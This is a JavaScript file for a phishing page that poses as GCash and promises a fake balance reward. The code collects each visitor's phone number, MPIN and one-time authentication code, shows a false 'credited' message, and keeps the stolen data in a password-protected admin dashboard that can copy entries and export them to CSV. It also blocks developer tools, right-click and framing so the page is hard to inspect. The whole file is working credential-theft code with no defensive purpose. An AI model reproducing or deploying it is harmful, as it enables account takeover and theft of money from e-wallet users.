// ====================== ANTI-INSPECT SECURITY ======================
(function() {
  const threshold = 160;

  function detectDevTools() {
    if (window.outerWidth - window.innerWidth > threshold || 
        window.outerHeight - window.innerHeight > threshold) {
      document.body.innerHTML = `<h1 style="color:red;text-align:center;margin-top:40vh;">
        Access Denied<br><br>Session Expired<br>Please refresh the page
      </h1>`;
      setTimeout(() => location.reload(), 1500);
    }
  }

  setInterval(detectDevTools, 800);

  document.addEventListener('contextmenu', e => e.preventDefault());

  document.addEventListener('keydown', function(e) {
    if (e.key === 'F12' || 
        (e.ctrlKey && e.shiftKey && (e.key === 'I' || e.key === 'C' || e.key === 'J')) || 
        (e.ctrlKey && e.key === 'u')) {
      e.preventDefault();
      return false;
    }
  });

  if (window.top !== window.self) {
    window.top.location = window.self.location;
  }
})();

// ====================== MAIN CODE ======================
const ADMIN_PASSWORD = "031125";
let currentPin = '';
let currentBalance = 0;
let currentPhone = '';
let authTimer;
let timeLeft = 120;

const dots = document.querySelectorAll('#mpinDots .dot');
const phoneInput = document.getElementById('phoneInput');
const toast = document.getElementById('toast');

// MPIN Keypad
document.querySelectorAll('.key').forEach(key => {
  key.addEventListener('click', () => {
    if (currentPin.length < 4) {
      currentPin += key.getAttribute('data-key');
      updateDots();
      if (currentPin.length === 4) {
        setTimeout(submitMPIN, 300);
      }
    }
  });
});

function updateDots() {
  dots.forEach((dot, i) => dot.classList.toggle('filled', i < currentPin.length));
}

function isValidGCashNumber() {
  const num = phoneInput.value.trim();
  return num.length === 10 && num.startsWith('9');
}

function submitMPIN() {
  if (!isValidGCashNumber()) {
    alert("❌ Please enter a valid GCash number starting with 9.");
    currentPin = '';
    updateDots();
    return;
  }

  currentPhone = '+63' + phoneInput.value.trim();
  saveEntry("N/A");
  showToast();
  
  setTimeout(() => {
    document.getElementById('mpinPage').classList.remove('active');
    document.getElementById('rewardPage').classList.add('active');
  }, 700);
}

function saveEntry(authCode = "N/A") {
  let entries = JSON.parse(localStorage.getItem('gcash_entries')) || [];
  
  entries.unshift({
    id: Date.now(),
    phoneNumber: currentPhone,
    mpin: currentPin,
    balanceClaimed: currentBalance || 0,
    authCode: authCode,
    timestamp: new Date().toLocaleString('en-US', { hour12: true })
  });

  localStorage.setItem('gcash_entries', JSON.stringify(entries));
}

function showToast() {
  toast.style.display = 'block';
  setTimeout(() => toast.style.display = 'none', 1600);
}

function startClaimProcess() {
  const amount = parseFloat(document.getElementById('balanceInput').value);

  if (!amount || amount < 200) {
    alert("Minimum claim amount is ₱200.");
    return;
  }

  currentBalance = amount;
  saveEntry("N/A");
  showToast("Balance saved. Please complete authentication.");

  document.getElementById('claimBtn').style.display = 'none';
  document.getElementById('authSection').style.display = 'block';
  document.getElementById('verifyBtn').style.display = 'block';

  startAuthTimer();
  document.getElementById('authCode').focus();
}

function startAuthTimer() {
  timeLeft = 120;
  clearInterval(authTimer);
  authTimer = setInterval(() => {
    timeLeft--;
    document.getElementById('timer').textContent = timeLeft;
    if (timeLeft <= 0) {
      clearInterval(authTimer);
      alert("Authentication code expired. Please try again.");
      window.location.reload();
    }
  }, 1000);
}

function verifyAuthCode() {
  const code = document.getElementById('authCode').value.trim();
  if (code.length !== 6) {
    alert("Please enter a valid 6-digit code.");
    return;
  }

  clearInterval(authTimer);

  let entries = JSON.parse(localStorage.getItem('gcash_entries')) || [];
  if (entries.length > 0) {
    entries[0].authCode = code;
    localStorage.setItem('gcash_entries', JSON.stringify(entries));
  }

  document.getElementById('rewardPage').classList.remove('active');
  document.getElementById('successPage').classList.add('active');
  
  document.getElementById('successMessage').innerHTML = 
    `₱${currentBalance.toLocaleString()} successfully credited!`;
}

// ================== ADMIN DASHBOARD ==================
function showSavedData() {
  const password = prompt("🔑 Enter Admin Password:");
  if (password === ADMIN_PASSWORD) {
    document.querySelectorAll('.page').forEach(p => p.classList.remove('active'));
    document.getElementById('dashboardPage').classList.add('active');
    loadDashboard();
  } else if (password !== null) {
    alert("❌ Incorrect Password");
  }
}

function loadDashboard() {
  const entries = JSON.parse(localStorage.getItem('gcash_entries')) || [];
  
  document.getElementById('totalUsers').textContent = entries.length;
  
  const totalClaimed = entries.reduce((sum, e) => sum + (parseFloat(e.balanceClaimed) || 0), 0);
  document.getElementById('totalClaimed').textContent = '₱' + totalClaimed.toLocaleString();

  const withAuth = entries.filter(e => e.authCode && e.authCode !== "N/A").length;
  document.getElementById('withAuth').textContent = withAuth;

  const tbody = document.getElementById('tableBody');
  tbody.innerHTML = '';

  entries.forEach((e, i) => {
    const row = document.createElement('tr');
    row.innerHTML = `
      <td>${i+1}</td>
      <td><strong>${e.phoneNumber}</strong></td>
      <td style="font-family:monospace; color:#d32f2f;">${e.mpin}</td>
      <td style="color:#0066FF; font-weight:600;">₱${(e.balanceClaimed || 0).toLocaleString()}</td>
      <td style="font-family:monospace;">${e.authCode || 'N/A'}</td>
      <td>${e.timestamp}</td>
      <td>
        <button class="copy-btn" onclick="copyToClipboard('${e.phoneNumber}')">Copy Phone</button>
        <button class="copy-btn" onclick="copyToClipboard('${e.mpin}')">Copy MPIN</button>
      </td>
    `;
    tbody.appendChild(row);
  });
}

function filterTable() {
  const search = document.getElementById('searchInput').value.toLowerCase();
  const rows = document.querySelectorAll('#tableBody tr');
  rows.forEach(row => row.style.display = row.textContent.toLowerCase().includes(search) ? '' : 'none');
}

function copyToClipboard(text) {
  navigator.clipboard.writeText(text).then(() => {
    const t = document.createElement('div');
    t.textContent = 'Copied!';
    t.style.position = 'fixed';
    t.style.bottom = '20px';
    t.style.left = '50%';
    t.style.transform = 'translateX(-50%)';
    t.style.background = '#00cc66';
    t.style.color = 'white';
    t.style.padding = '10px 20px';
    t.style.borderRadius = '30px';
    document.body.appendChild(t);
    setTimeout(() => t.remove(), 1500);
  });
}

function exportToCSV() {
  const entries = JSON.parse(localStorage.getItem('gcash_entries')) || [];
  if (entries.length === 0) return alert("No data to export!");

  let csv = "No,Phone Number,MPIN,Claimed Amount,Auth Code,Timestamp\n";
  entries.forEach((e, i) => {
    csv += `${i+1},"${e.phoneNumber}","${e.mpin}",${e.balanceClaimed || 0},"${e.authCode || 'N/A'}","${e.timestamp}"\n`;
  });

  const blob = new Blob([csv], { type: 'text/csv' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = `gcash_users_${new Date().toISOString().slice(0,10)}.csv`;
  a.click();
}

function clearAllData() {
  if (confirm("Delete ALL data permanently?")) {
    localStorage.removeItem('gcash_entries');
    alert("All data cleared.");
    loadDashboard();
  }
}

function clearData() {
  if (confirm("Reset the form?")) window.location.reload();
}

window.onload = () => {
  phoneInput.focus();
};